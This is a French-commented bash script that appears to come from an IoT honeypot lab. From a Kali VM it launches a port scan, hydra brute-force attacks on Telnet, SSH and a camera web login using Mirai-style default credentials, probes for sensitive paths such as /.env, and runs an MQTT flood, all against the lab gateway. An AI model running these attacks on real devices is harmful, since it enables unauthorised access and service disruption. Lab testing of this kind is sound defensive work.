#!/usr/bin/env bash
# Scénarios d'attaques contrôlées — À EXÉCUTER SUR LA VM KALI UNIQUEMENT.
# Cible : EXCLUSIVEMENT la passerelle du laboratoire (règle éthique du projet).
#
#   ./kali_attacks.sh <IP_PASSERELLE> [all|scan|telnet|ssh|web|probe|mqtt]
#
# Prérequis Kali : sudo apt install -y nmap hydra curl python3-paho-mqtt
set -uo pipefail
TARGET="${1:?Usage: $0 <IP_PASSERELLE> [all|scan|telnet|ssh|web|probe|mqtt]}"
WHAT="${2:-all}"
DIR="$(cd "$(dirname "$0")" && pwd)"

printf "root\nadmin\nuser\nsupport\n" > /tmp/users.txt
printf "1234\nadmin\npassword\nxc3511\nvizxv\n888888\n" > /tmp/pass.txt

run() { [[ "$WHAT" == "all" || "$WHAT" == "$1" ]]; }

if run scan; then
  echo "### 1. Reconnaissance : scan de ports SYN"
  sudo nmap -sS -Pn -T4 -p 1-9000 "$TARGET"
fi
if run telnet; then
  echo "### 2. Brute-force Telnet (Cowrie, port 23) — signature Mirai"
  hydra -L /tmp/users.txt -P /tmp/pass.txt -t 4 "telnet://$TARGET"
fi
if run ssh; then
  echo "### 3. Brute-force SSH (Cowrie, port 2222)"
  hydra -L /tmp/users.txt -P /tmp/pass.txt -t 4 -s 2222 "ssh://$TARGET"
fi
if run web; then
  echo "### 4. Brute-force interface web de la caméra (port 8080)"
  hydra -L /tmp/users.txt -P /tmp/pass.txt -s 8080 "$TARGET" http-post-form "/login:username=^USER^&password=^PASS^:Identifiants invalides"
fi
if run probe; then
  echo "### 5. Sondage d'URLs vulnérables sur la caméra"
  for path in /cgi-bin/login.cgi /shell /config.bin /system.ini /onvif/device_service /.env /admin; do
    curl -s -o /dev/null -w "%{http_code} $path\n" "http://$TARGET:8080$path"
  done
fi
if run mqtt; then
  echo "### 6. Flood / injection MQTT"
  python3 "$DIR/mqtt_flood.py" "$TARGET" 600
fi
echo "Terminé."
